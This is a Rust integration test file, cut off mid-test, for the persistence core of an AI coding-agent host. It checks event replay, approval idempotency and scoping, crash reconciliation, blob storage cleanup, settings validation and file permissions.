//! Integration tests for `kingscode-core` SQLite persistence, event-bus sequencing,
//! idempotent approvals, crash reconciliation, and file permissions.

use std::fmt::Debug;

use kingscode_core::queue::NewQueuedMessage;
use kingscode_core::rules::{RuleVerdict, permission_subject, rule_candidate};
use kingscode_core::{CoreDb, CoreError, CoreStore, reconcile_on_startup};
use kingscode_protocol::{
    AcpAgentConfig, AcpAgentEnvVar, AppSettings, ApprovalDecision, ApprovalRuleDecision,
    ApprovalRulesUpsertParams, ApprovalStatus, CheckpointFileSummary, DurableEvent, EphemeralDelta,
    InteractionMode, Project, ProjectAddParams, ProviderKind, RuntimeMode, Thread,
    ThreadCreateParams, ThreadEventRecord, ThreadStatus, TurnStatus,
};

fn ok_or_panic<T, E: Debug>(res: Result<T, E>, ctx: &str) -> T {
    match res {
        Ok(val) => val,
        Err(err) => panic!("{ctx}: {err:?}"),
    }
}

#[tokio::test]
async fn durable_events_keep_monotonic_seq_and_after_seq_replay() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let proj_dir = ok_or_panic(tempfile::tempdir(), "proj tempdir");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db.clone());

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let dir_mode = ok_or_panic(std::fs::metadata(data_dir.path()), "dir meta")
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(dir_mode, 0o700);
        let db_mode = ok_or_panic(std::fs::metadata(db.db_path()), "db meta")
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(db_mode, 0o600);
    }

    let project = ok_or_panic(
        store
            .add_project(ProjectAddParams {
                id: None,
                root_path: proj_dir.path().to_string_lossy().into_owned(),
                name: Some("TestRepo".to_string()),
                setup_script: None,
            })
            .await,
        "add_project",
    );

    let thread = ok_or_panic(
        store
            .create_thread(
                ThreadCreateParams {
                    id: None,
                    project_id: project.id.clone(),
                    title: Some("First thread".to_string()),
                    provider: None,
                    provider_agent_id: None,
                    model: None,
                    workspace_mode: None,
                    runtime_mode: None,
                    interaction_mode: None,
                    branch: None,
                    base_ref: None,
                    worktree_path: None,
                    start_from_origin: None,
                    initial_message: None,
                    worktree_submodules: None,
                },
                "opencode",
            )
            .await,
        "create_thread",
    );

    let turn = ok_or_panic(store.create_turn(&thread.id).await, "create_turn");
    assert_eq!(turn.turn_index, 1);

    let r1 = ok_or_panic(
        store
            .append_durable_event(
                &thread.id,
                Some(&turn.id),
                DurableEvent::TurnStarted {
                    thread_id: thread.id.clone(),
                    turn_id: turn.id.clone(),
                    turn_index: 1,
                    started_at_ms: 1000,
                },
            )
            .await,
        "event 1",
    );
    assert_eq!(r1.seq, 1);

    store.publish_ephemeral_delta(
        &thread.id,
        EphemeralDelta::TextDelta {
            thread_id: thread.id.clone(),
            turn_id: turn.id.clone(),
            message_id: "msg-1".to_string(),
            content_index: 0,
            offset: 0,
            text: "Hello ".to_string(),
        },
    );

    let sub_mid = ok_or_panic(
        store.subscribe_thread(&thread.id, 0).await,
        "subscribe mid-turn",
    );
    assert_eq!(sub_mid.initial.events.len(), 1);
    assert_eq!(sub_mid.initial.in_flight.messages.len(), 1);

    let r2 = ok_or_panic(
        store
            .append_durable_event(
                &thread.id,
                Some(&turn.id),
                DurableEvent::MessageCompleted {
                    thread_id: thread.id.clone(),
                    turn_id: turn.id.clone(),
                    message_id: "msg-1".to_string(),
                    content_index: 0,
                    text: "Hello world".to_string(),
                },
            )
            .await,
        "event 2",
    );
    assert_eq!(r2.seq, 2);

    let sub_after = ok_or_panic(
        store.subscribe_thread(&thread.id, 1).await,
        "subscribe afterSeq=1",
    );
    assert_eq!(sub_after.initial.events.len(), 1);
    let Some(replayed) = sub_after.initial.events.first() else {
        panic!("expected replayed event seq=2");
    };
    assert_eq!(replayed.seq, 2);
    assert_eq!(sub_after.initial.last_replayed_seq, 2);
    assert!(sub_after.initial.in_flight.messages.is_empty());

    ok_or_panic(db.checkpoint_and_optimize().await, "checkpoint");
    db.close().await;
}

#[tokio::test]
async fn idempotent_approval_and_startup_reconciliation() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let proj_dir = ok_or_panic(tempfile::tempdir(), "proj tempdir");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db.clone());

    let project = ok_or_panic(
        store
            .add_project(ProjectAddParams {
                id: None,
                root_path: proj_dir.path().to_string_lossy().into_owned(),
                name: None,
                setup_script: None,
            })
            .await,
        "add_project",
    );
    let thread = ok_or_panic(
        store
            .create_thread(
                ThreadCreateParams {
                    id: None,
                    project_id: project.id.clone(),
                    title: None,
                    provider: None,
                    provider_agent_id: None,
                    model: None,
                    workspace_mode: None,
                    runtime_mode: None,
                    interaction_mode: None,
                    branch: None,
                    base_ref: None,
                    worktree_path: None,
                    start_from_origin: None,
                    initial_message: None,
                    worktree_submodules: None,
                },
                "opencode",
            )
            .await,
        "create_thread",
    );
    let turn = ok_or_panic(store.create_turn(&thread.id).await, "create_turn");
    ok_or_panic(
        store
            .update_thread_status(&thread.id, ThreadStatus::WaitingApproval, None)
            .await,
        "set waiting",
    );

    let approval = ok_or_panic(
        store
            .insert_pending_approval(
                &thread.id,
                Some(&turn.id),
                "bash",
                "Run cargo test",
                serde_json::json!({ "command": "cargo test" }),
                None,
            )
            .await,
        "insert approval",
    );

    let first = ok_or_panic(
        store
            .resolve_pending_approval(&approval.id, ApprovalDecision::AllowOnce)
            .await,
        "first resolve",
    );
    assert!(!first.already_resolved);
    assert_eq!(first.approval.status, ApprovalStatus::Approved);

    let second = ok_or_panic(
        store
            .resolve_pending_approval(&approval.id, ApprovalDecision::Deny)
            .await,
        "second resolve",
    );
    assert!(second.already_resolved);
    assert_eq!(second.approval.status, ApprovalStatus::Approved);

    // Insert another pending approval and leave turn running, then simulate crash restart.
    let stale_approval = ok_or_panic(
        store
            .insert_pending_approval(
                &thread.id,
                Some(&turn.id),
                "write",
                "Write file",
                serde_json::json!({}),
                None,
            )
            .await,
        "insert stale approval",
    );

    let report = ok_or_panic(reconcile_on_startup(&store).await, "reconcile");
    assert_eq!(report.interrupted_turns, 1);
    assert_eq!(report.expired_approvals, 1);
    assert_eq!(report.reset_threads, 1);

    let reloaded_thread = ok_or_panic(store.get_thread(&thread.id).await, "get_thread");
    assert_eq!(reloaded_thread.status, ThreadStatus::Idle);

    let turns = ok_or_panic(store.list_turns(&thread.id).await, "list_turns");
    let Some(reloaded_turn) = turns.first() else {
        panic!("expected 1 turn");
    };
    assert_eq!(reloaded_turn.status, TurnStatus::Interrupted);

    let reloaded_approval = ok_or_panic(
        store.get_approval(&stale_approval.id).await,
        "get stale approval",
    );
    assert_eq!(reloaded_approval.status, ApprovalStatus::Expired);

    db.close().await;
}

#[tokio::test]
async fn thread_records_follow_the_latest_turn() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let proj_dir = ok_or_panic(tempfile::tempdir(), "proj tempdir");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db.clone());

    let project = ok_or_panic(
        store
            .add_project(ProjectAddParams {
                id: None,
                root_path: proj_dir.path().to_string_lossy().into_owned(),
                name: None,
                setup_script: None,
            })
            .await,
        "add_project",
    );
    let thread = ok_or_panic(
        store
            .create_thread(
                ThreadCreateParams {
                    id: None,
                    project_id: project.id.clone(),
                    title: None,
                    provider: None,
                    provider_agent_id: None,
                    model: None,
                    workspace_mode: None,
                    runtime_mode: None,
                    interaction_mode: None,
                    branch: None,
                    base_ref: None,
                    worktree_path: None,
                    start_from_origin: None,
                    initial_message: None,
                    worktree_submodules: None,
                },
                "opencode",
            )
            .await,
        "create_thread",
    );
    assert_eq!(thread.latest_turn_id, None);
    assert_eq!(thread.latest_turn_status, None);

    let mut global_rx = store.subscribe_global_threads();
    let mut next_published_thread = || loop {
        let item = ok_or_panic(global_rx.try_recv(), "published thread_updated");
        if let DurableEvent::ThreadUpdated { thread } = item.event {
            break thread;
        }
    };

    for expected_turn_count in 1..=2 {
        let turn = ok_or_panic(store.create_turn(&thread.id).await, "create_turn");
        assert_eq!(turn.turn_index, expected_turn_count);
        ok_or_panic(
            store
                .update_thread_status(&thread.id, ThreadStatus::Running, None)
                .await,
            "set running",
        );
        let running = next_published_thread();
        assert_eq!(running.latest_turn_id.as_deref(), Some(turn.id.as_str()));
        assert_eq!(running.latest_turn_status, Some(TurnStatus::Running));
        assert_eq!(running.latest_turn_started_at_ms, Some(turn.started_at_ms));
        assert_eq!(running.latest_turn_finished_at_ms, None);

        ok_or_panic(
            store
                .finish_turn(&turn.id, TurnStatus::Completed, None, None, None)
                .await,
            "finish_turn",
        );
        ok_or_panic(
            store
                .update_thread_status(&thread.id, ThreadStatus::Idle, None)
                .await,
            "set idle",
        );
        let finished = next_published_thread();
        assert_eq!(finished.latest_turn_id.as_deref(), Some(turn.id.as_str()));
        assert_eq!(finished.latest_turn_status, Some(TurnStatus::Completed));
        assert!(finished.latest_turn_finished_at_ms.is_some());

        // One row per thread, however many turns it has.
        let listed = ok_or_panic(store.list_threads(None, false).await, "list_threads");
        assert_eq!(listed, vec![finished]);
    }

    db.close().await;
}

#[tokio::test]
async fn ui_settings_blob_round_trips_and_overwrites() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db.clone());

    let initial = ok_or_panic(store.get_ui_settings().await, "get_ui_settings initial");
    assert_eq!(initial, None);

    let first = serde_json::json!({ "providerHealthRefreshInterval": 60000 });
    ok_or_panic(store.set_ui_settings(&first).await, "set_ui_settings first");
    let loaded = ok_or_panic(store.get_ui_settings().await, "get_ui_settings first");
    assert_eq!(loaded, Some(first));

    let second = serde_json::json!({ "providerHealthRefreshInterval": 120000 });
    ok_or_panic(
        store.set_ui_settings(&second).await,
        "set_ui_settings second",
    );
    let reloaded = ok_or_panic(store.get_ui_settings().await, "get_ui_settings second");
    assert_eq!(reloaded, Some(second));

    db.close().await;
}

#[tokio::test]
async fn set_settings_rejects_invalid_agent_env() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db.clone());
    let var = |name: &str, value: &str| AcpAgentEnvVar {
        name: name.to_string(),
        value: value.to_string(),
    };
    let with_env = |env: Vec<AcpAgentEnvVar>| {
        let mut settings = AppSettings::default();
        for agent in &mut settings.acp_agents {
            agent.env = env.clone();
        }
        settings
    };

    let too_many = (0..65).map(|n| var(&format!("V{n}"), "")).collect();
    let rejected = [
        vec![var("", "x")],
        vec![var("1ST", "x")],
        vec![var("HAS-DASH", "x")],
        vec![var("KEY=value", "x")],
        vec![var(&"N".repeat(129), "x")],
        vec![var("TWICE", "a"), var("TWICE", "b")],
        vec![var("BIG", &"v".repeat(32 * 1024 + 1))],
        vec![var("NUL", "a\0b")],
        too_many,
    ];
    for env in rejected {
        let outcome = store.set_settings(&with_env(env)).await;
        assert!(
            matches!(outcome, Err(CoreError::InvalidInput(_))),
            "expected InvalidInput, got {outcome:?}"
        );
    }

    let valid = with_env(vec![
        var("_UNDER", ""),
        var(&"N".repeat(128), &"v".repeat(32 * 1024)),
    ]);
    ok_or_panic(store.set_settings(&valid).await, "set_settings");
    let loaded = ok_or_panic(store.get_settings().await, "get_settings");
    assert_eq!(loaded, valid);

    db.close().await;
}

#[tokio::test]
async fn saved_settings_gain_missing_default_agents() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db.clone());

    // Settings saved before Codex and Antigravity were built in: one edited, disabled agent.
    let mut saved = AppSettings::default();
    saved
        .acp_agents
        .retain(|agent| agent.id == "opencode" || agent.id == "claude-code");
    for agent in &mut saved.acp_agents {
        agent.enabled = false;
        // As saved before agents had a provider (the field defaults to ACP).
        agent.provider = ProviderKind::Acp;
    }
    ok_or_panic(store.set_settings(&saved).await, "set_settings");

    let loaded = ok_or_panic(store.get_settings().await, "get_settings");
    let ids: Vec<&str> = loaded
        .acp_agents
        .iter()
        .map(|agent| agent.id.as_str())
        .collect();
    assert_eq!(
        ids,
        vec!["opencode", "claude-code", "codex-acp", "antigravity-acp"]
    );
    assert!(
        loaded
            .acp_agents
            .iter()
            .any(|agent| agent.id == "opencode" && !agent.enabled),
        "saved agents keep their edits"
    );
    assert!(
        loaded
            .acp_agents
            .iter()
            .any(|agent| agent.id == "claude-code"
                && !agent.enabled
                && agent.provider == ProviderKind::ClaudeCode),
        "built-in agents keep their built-in provider"
    );

    db.close().await;
}

#[tokio::test]
async fn update_thread_model_selection_updates_model_and_clears_session_on_agent_switch() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let proj_dir = ok_or_panic(tempfile::tempdir(), "proj tempdir");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db.clone());

    let project = ok_or_panic(
        store
            .add_project(ProjectAddParams {
                id: None,
                root_path: proj_dir.path().to_string_lossy().into_owned(),
                name: Some("ModelRepo".to_string()),
                setup_script: None,
            })
            .await,
        "add_project",
    );
    let thread = ok_or_panic(
        store
            .create_thread(
                ThreadCreateParams {
                    id: None,
                    project_id: project.id.clone(),
                    title: Some("Model Switch".to_string()),
                    provider: None,
                    provider_agent_id: None,
                    model: Some("default".to_string()),
                    workspace_mode: None,
                    runtime_mode: None,
                    interaction_mode: None,
                    branch: None,
                    base_ref: None,
                    worktree_path: None,
                    start_from_origin: None,
                    initial_message: None,
                    worktree_submodules: None,
                },
                "opencode",
            )
            .await,
        "create_thread",
    );
    ok_or_panic(
        store
            .update_thread_provider_session_id(&thread.id, "sess-old")
            .await,
        "seed provider_session_id",
    );

    let same_agent = ok_or_panic(
        store
            .update_thread_model_selection(&thread.id, Some("opus"), Some("opencode"))
            .await,
        "same agent model change",
    );
    assert_eq!(same_agent.model.as_deref(), Some("opus"));
    assert_eq!(same_agent.provider_agent_id, "opencode");
    assert_eq!(same_agent.provider_session_id.as_deref(), Some("sess-old"));

    let switched_agent = ok_or_panic(
        store
            .update_thread_model_selection(&thread.id, Some("sonnet"), Some("claude-agent-acp"))
            .await,
        "switched agent model change",
    );
    assert_eq!(switched_agent.model.as_deref(), Some("sonnet"));
    assert_eq!(switched_agent.provider_agent_id, "claude-agent-acp");
    assert_eq!(switched_agent.provider_session_id, None);
    assert_eq!(switched_agent.provider, ProviderKind::Acp);

    // The provider follows the agent both onto Claude Code and off it.
    let to_claude = ok_or_panic(
        store
            .update_thread_model_selection(&thread.id, Some("opus"), Some("claude-code"))
            .await,
        "switch to claude code",
    );
    assert_eq!(to_claude.provider, ProviderKind::ClaudeCode);
    let off_claude = ok_or_panic(
        store
            .update_thread_model_selection(&thread.id, None, Some("opencode"))
            .await,
        "switch off claude code",
    );
    assert_eq!(off_claude.provider, ProviderKind::Acp);
    assert_eq!(off_claude.provider_agent_id, "opencode");

    db.close().await;
}

#[tokio::test]
async fn blob_atomic_store_range_read_bind_and_delete() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let proj_dir = ok_or_panic(tempfile::tempdir(), "proj tempdir");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db.clone());

    let project = ok_or_panic(
        store
            .add_project(ProjectAddParams {
                id: None,
                root_path: proj_dir.path().to_string_lossy().into_owned(),
                name: Some("BlobRepo".to_string()),
                setup_script: None,
            })
            .await,
        "add_project",
    );
    let thread = ok_or_panic(
        store
            .create_thread(
                ThreadCreateParams {
                    id: None,
                    project_id: project.id.clone(),
                    title: None,
                    provider: None,
                    provider_agent_id: None,
                    model: None,
                    workspace_mode: None,
                    runtime_mode: None,
                    interaction_mode: None,
                    branch: None,
                    base_ref: None,
                    worktree_path: None,
                    start_from_origin: None,
                    initial_message: None,
                    worktree_submodules: None,
                },
                "opencode",
            )
            .await,
        "create_thread",
    );

    let payload = b"0123456789abcdef";
    let rec = ok_or_panic(
        store
            .store_blob_with_id("upload_1", None, "attachment", "text/plain", payload)
            .await,
        "store_blob_with_id",
    );
    assert_eq!(rec.storage_relpath, "uploads/upload_1.blob");
    let unbound_path = ok_or_panic(store.blob_abs_path(&rec), "blob_abs_path");
    assert!(unbound_path.exists());

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = ok_or_panic(std::fs::metadata(&unbound_path), "blob meta")
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(mode, 0o600);
    }

    let (_, slice) = ok_or_panic(store.read_blob_range("upload_1", 4, 6).await, "range read");
    assert_eq!(slice, b"456789");

    let bound = ok_or_panic(
        store.bind_blob_to_thread("upload_1", &thread.id).await,
        "bind_blob_to_thread",
    );
    assert_eq!(bound.thread_id.as_deref(), Some(thread.id.as_str()));
    assert_eq!(
        bound.storage_relpath,
        format!("{}/upload_1.blob", thread.id)
    );
    assert!(!unbound_path.exists());
    let bound_path = ok_or_panic(store.blob_abs_path(&bound), "bound_path");
    assert!(bound_path.exists());

    // A bound blob belongs to its message, so releasing the composer upload must not delete it.
    let deleted = ok_or_panic(
        store.delete_unbound_blob("upload_1").await,
        "delete_unbound_blob bound",
    );
    assert!(!deleted);
    assert!(bound_path.exists());
    assert!(store.get_blob("upload_1").await.is_ok());

    ok_or_panic(
        store
            .store_blob_with_id("upload_2", None, "attachment", "text/plain", payload)
            .await,
        "store_blob_with_id upload_2",
    );
    let deleted = ok_or_panic(
        store.delete_unbound_blob("upload_2").await,
        "delete_unbound_blob pending",
    );
    assert!(deleted);
    assert!(store.get_blob("upload_2").await.is_err());

    db.close().await;
}

#[tokio::test]
async fn append_durable_event_spills_large_tool_payloads_to_blobs() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let proj_dir = ok_or_panic(tempfile::tempdir(), "proj tempdir");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db.clone());

    let project = ok_or_panic(
        store
            .add_project(ProjectAddParams {
                id: None,
                root_path: proj_dir.path().to_string_lossy().into_owned(),
                name: Some("SpillRepo".to_string()),
                setup_script: None,
            })
            .await,
        "add_project",
    );
    let thread = ok_or_panic(
        store
            .create_thread(
                ThreadCreateParams {
                    id: None,
                    project_id: project.id.clone(),
                    title: None,
                    provider: None,
                    provider_agent_id: None,
                    model: None,
                    workspace_mode: None,
                    runtime_mode: None,
                    interaction_mode: None,
                    branch: None,
                    base_ref: None,
                    worktree_path: None,
                    start_from_origin: None,
                    initial_message: None,
                    worktree_submodules: None,
                },
                "opencode",
            )
            .await,
        "create_thread",
    );
    let turn = ok_or_panic(store.create_turn(&thread.id).await, "create_turn");

    let big_input = "a".repeat(70 * 1024);
    let started = ok_or_panic(
        store
            .append_durable_event(
                &thread.id,
                Some(&turn.id),
                DurableEvent::ToolCallStarted {
                    thread_id: thread.id.clone(),
                    turn_id: turn.id.clone(),
                    call_id: "call-1".to_string(),
                    title: "Read".to_string(),
                    tool_kind: "read".to_string(),
                    raw_input: serde_json::json!({ "data": big_input }),
                    parent_call_id: None,
                },
            )
            .await,
        "append ToolCallStarted",
    );
    match &started.event {
        DurableEvent::ToolCallStarted { raw_input, .. } => {
            assert_eq!(
                raw_input.get("truncated").and_then(|v| v.as_bool()),
                Some(true)
            );
            let blob_id = match raw_input.get("blobId").and_then(|v| v.as_str()) {
                Some(id) => id,
                None => panic!("expected spilled input blobId"),
            };
            let (_, bytes) = ok_or_panic(store.read_blob_bytes(blob_id).await, "read input blob");
            assert!(bytes.len() > kingscode_core::BLOB_SPILL_THRESHOLD_BYTES);
        }
        other => panic!("unexpected event variant: {other:?}"),
    }

    let big_output = "Z".repeat(72 * 1024);
    let finished = ok_or_panic(
        store
            .append_durable_event(
                &thread.id,
                Some(&turn.id),
                DurableEvent::ToolCallFinished {
                    thread_id: thread.id.clone(),
                    turn_id: turn.id.clone(),
                    call_id: "call-1".to_string(),
                    status: "completed".to_string(),
                    output: Some(big_output.clone()),
                    raw_output: Some(serde_json::json!({ "payload": big_output })),
                    images: Vec::new(),
                },
            )
            .await,
        "append ToolCallFinished",
    );
    match &finished.event {
        DurableEvent::ToolCallFinished {
            output, raw_output, ..
        } => {
            let summary = match output {
                Some(s) => s,
                None => panic!("expected truncated output string"),
            };
            assert!(summary.len() < 8 * 1024);
            assert!(summary.contains("full output in blob "));
            let raw = match raw_output {
                Some(v) => v,
                None => panic!("expected spilled raw_output"),
            };
            assert_eq!(raw.get("truncated").and_then(|v| v.as_bool()), Some(true));
        }
        other => panic!("unexpected event variant: {other:?}"),
    }

    db.close().await;
}

#[tokio::test]
async fn delete_thread_and_remove_project_clean_up_blob_rows_and_files() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let proj_dir_a = ok_or_panic(tempfile::tempdir(), "proj a");
    let proj_dir_b = ok_or_panic(tempfile::tempdir(), "proj b");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db.clone());

    let proj_a = ok_or_panic(
        store
            .add_project(ProjectAddParams {
                id: None,
                root_path: proj_dir_a.path().to_string_lossy().into_owned(),
                name: Some("A".to_string()),
                setup_script: None,
            })
            .await,
        "add proj a",
    );
    let proj_b = ok_or_panic(
        store
            .add_project(ProjectAddParams {
                id: None,
                root_path: proj_dir_b.path().to_string_lossy().into_owned(),
                name: Some("B".to_string()),
                setup_script: None,
            })
            .await,
        "add proj b",
    );
    let thread_a = ok_or_panic(
        store
            .create_thread(
                ThreadCreateParams {
                    id: None,
                    project_id: proj_a.id.clone(),
                    title: None,
                    provider: None,
                    provider_agent_id: None,
                    model: None,
                    workspace_mode: None,
                    runtime_mode: None,
                    interaction_mode: None,
                    branch: None,
                    base_ref: None,
                    worktree_path: None,
                    start_from_origin: None,
                    initial_message: None,
                    worktree_submodules: None,
                },
                "opencode",
            )
            .await,
        "create thread a",
    );
    let thread_b = ok_or_panic(
        store
            .create_thread(
                ThreadCreateParams {
                    id: None,
                    project_id: proj_b.id.clone(),
                    title: None,
                    provider: None,
                    provider_agent_id: None,
                    model: None,
                    workspace_mode: None,
                    runtime_mode: None,
                    interaction_mode: None,
                    branch: None,
                    base_ref: None,
                    worktree_path: None,
                    start_from_origin: None,
                    initial_message: None,
                    worktree_submodules: None,
                },
                "opencode",
            )
            .await,
        "create thread b",
    );

    let rec_a = ok_or_panic(
        store
            .store_blob_with_id(
                "blob_a",
                Some(&thread_a.id),
                "tool_output",
                "text/plain",
                b"aaa",
            )
            .await,
        "store blob a",
    );
    let rec_b = ok_or_panic(
        store
            .store_blob_with_id(
                "blob_b",
                Some(&thread_b.id),
                "tool_output",
                "text/plain",
                b"bbb",
            )
            .await,
        "store blob b",
    );
    let path_a = ok_or_panic(store.blob_abs_path(&rec_a), "path a");
    let path_b = ok_or_panic(store.blob_abs_path(&rec_b), "path b");
    assert!(path_a.exists() && path_b.exists());

    assert!(ok_or_panic(
        store.delete_thread(&thread_a.id).await,
        "delete thread a"
    ));
    assert!(!path_a.exists());
    assert!(store.get_blob("blob_a").await.is_err());

    assert!(ok_or_panic(
        store.remove_project(&proj_b.id).await,
        "remove proj b"
    ));
    assert!(!path_b.exists());
    assert!(store.get_blob("blob_b").await.is_err());

    db.close().await;
}

#[tokio::test]
async fn reconcile_sweeps_expired_unbound_and_orphaned_blob_files() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db.clone());

    let recent_rec = ok_or_panic(
        store
            .store_blob_with_id("recent_up", None, "attachment", "image/png", b"png")
            .await,
        "store recent",
    );
    let recent_path = ok_or_panic(store.blob_abs_path(&recent_rec), "recent_path");

    // Simulate a stray file & tmp file left behind by an unclean exit.
    let uploads_dir = db.blobs_dir().join("uploads");
    let stray_file = uploads_dir.join("stray.blob");
    let tmp_file = uploads_dir.join(".tmp-stale");
    ok_or_panic(std::fs::write(&stray_file, b"stray"), "write stray");
    ok_or_panic(std::fs::write(&tmp_file, b"tmp"), "write tmp");

    let expired_rec = ok_or_panic(
        store
            .store_blob_with_id("old_up", None, "attachment", "image/png", b"old")
            .await,
        "store expired",
    );
    let expired_path = ok_or_panic(store.blob_abs_path(&expired_rec), "expired_path");
    let far_future_ms =
        expired_rec.created_at_ms + kingscode_core::DEFAULT_UNBOUND_BLOB_MAX_AGE_MS + 10_000;

    let report = ok_or_panic(reconcile_on_startup(&store).await, "reconcile_on_startup");
    // Startup removes stray.blob and .tmp-stale while preserving unexpired recent/old uploads.
    assert_eq!(report.removed_orphaned_blobs, 2);
    assert!(!stray_file.exists());
    assert!(!tmp_file.exists());
    assert!(recent_path.exists());
    assert!(expired_path.exists());

    // Simulate age-out GC > 24h later.
    let expired_swept = ok_or_panic(
        store
            .gc_orphaned_blobs(
                far_future_ms,
                kingscode_core::DEFAULT_UNBOUND_BLOB_MAX_AGE_MS,
                true,
            )
            .await,
        "age gc",
    );
    assert_eq!(expired_swept, 2);
    assert!(!expired_path.exists());
    assert!(!recent_path.exists());

    db.close().await;
}

#[tokio::test]
async fn allow_project_stores_a_rule_scoped_to_project_and_agent() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db);

    let mut threads = Vec::new();
    let mut project_dirs = Vec::new();
    for (name, agent) in [("A", "opencode"), ("A", "claude"), ("B", "opencode")] {
        let project_id = match threads.first() {
            Some((_, project_id, _)) if name == "A" => String::clone(project_id),
            _ => {
                let dir = ok_or_panic(tempfile::tempdir(), "proj tempdir");
                let project = ok_or_panic(
                    store
                        .add_project(ProjectAddParams {
                            id: None,
                            root_path: dir.path().to_string_lossy().into_owned(),
                            name: Some(name.to_string()),
                            setup_script: None,
                        })
                        .await,
                    "add_project",
                );
                project_dirs.push(dir);
                project.id
            }
        };
        let thread = ok_or_panic(
            store
                .create_thread(
                    ThreadCreateParams {
                        id: None,
                        project_id: project_id.clone(),
                        title: None,
                        provider: None,
                        provider_agent_id: Some(agent.to_string()),
                        model: None,
                        workspace_mode: None,
                        runtime_mode: None,
                        interaction_mode: None,
                        branch: None,
                        base_ref: None,
                        worktree_path: None,
                        start_from_origin: None,
                        initial_message: None,
                        worktree_submodules: None,
                    },
                    agent,
                )
                .await,
            "create_thread",
        );
        threads.push((thread.id, project_id, agent));
    }
    let Some((thread_a, _, _)) = threads.first() else {
        panic!("expected threads");
    };

    let params = serde_json::json!({
        "toolCall": { "kind": "execute", "rawInput": { "command": "cargo test --workspace" } }
    });
    let subject = permission_subject(&params, std::path::Path::new("/"));
    let candidate = rule_candidate(&subject);
    assert_eq!(
        candidate.as_ref().map(|c| c.pattern.as_str()),
        Some("cargo test --workspace")
    );

    // A request with no candidate can't become a rule.
    let unsafe_approval = ok_or_panic(
        store
            .insert_pending_approval(thread_a, None, "execute", "a && b", params.clone(), None)
            .await,
        "insert unsafe approval",
    );
    match store
        .resolve_pending_approval(&unsafe_approval.id, ApprovalDecision::AllowProject)
        .await
    {
        Err(CoreError::InvalidInput(_)) => {}
        other => panic!("expected InvalidInput, got {other:?}"),
    }

    let approval = ok_or_panic(
        store
            .insert_pending_approval(thread_a, None, "execute", "cargo test", params, candidate)
            .await,
        "insert approval",
    );
    assert_eq!(
        ok_or_panic(store.get_approval(&approval.id).await, "get_approval").rule_candidate,
        approval.rule_candidate
    );
    let before = ok_or_panic(
        store.evaluate_approval_rules(thread_a, &subject).await,
        "evaluate before",
    );
    assert_eq!(before, RuleVerdict::Ask);

    let resolved = ok_or_panic(
        store
            .resolve_pending_approval(&approval.id, ApprovalDecision::AllowProject)
            .await,
        "resolve allow_project",
    );
    assert_eq!(resolved.approval.status, ApprovalStatus::Approved);

    let mut verdicts = Vec::new();
    for (thread_id, _, _) in &threads {
        verdicts.push(ok_or_panic(
            store.evaluate_approval_rules(thread_id, &subject).await,
            "evaluate after",
        ));
    }
    // Same project and agent only: not another agent, not another project.
    assert_eq!(
        verdicts,
        vec![RuleVerdict::Allow, RuleVerdict::Ask, RuleVerdict::Ask]
    );
}

#[tokio::test]
async fn queue_keeps_order_through_front_inserts_moves_edits_and_removals() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let proj_dir = ok_or_panic(tempfile::tempdir(), "proj tempdir");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db);
    let project = ok_or_panic(
        store
            .add_project(ProjectAddParams {
                id: None,
                root_path: proj_dir.path().to_string_lossy().into_owned(),
                name: None,
                setup_script: None,
            })
            .await,
        "add_project",
    );
    let thread = ok_or_panic(
        store
            .create_thread(
                ThreadCreateParams {
                    id: None,
                    project_id: project.id,
                    title: None,
                    provider: None,
                    provider_agent_id: None,
                    model: None,
                    workspace_mode: None,
                    runtime_mode: None,
                    interaction_mode: None,
                    branch: None,
                    base_ref: None,
                    worktree_path: None,
                    start_from_origin: None,
                    initial_message: None,
                    worktree_submodules: None,
                },
                "opencode",
            )
            .await,
        "create_thread",
    );
    let message = |text: &str| NewQueuedMessage {
        text: text.to_string(),
        message_id: Some(format!("msg-{text}")),
        ..NewQueuedMessage::default()
    };
    let texts = |list: &[kingscode_protocol::QueuedMessage]| {
        list.iter()
            .map(|item| item.text.clone())
            .collect::<Vec<_>>()
    };

    let a = ok_or_panic(
        store.enqueue_message(&thread.id, message("a"), false).await,
        "a",
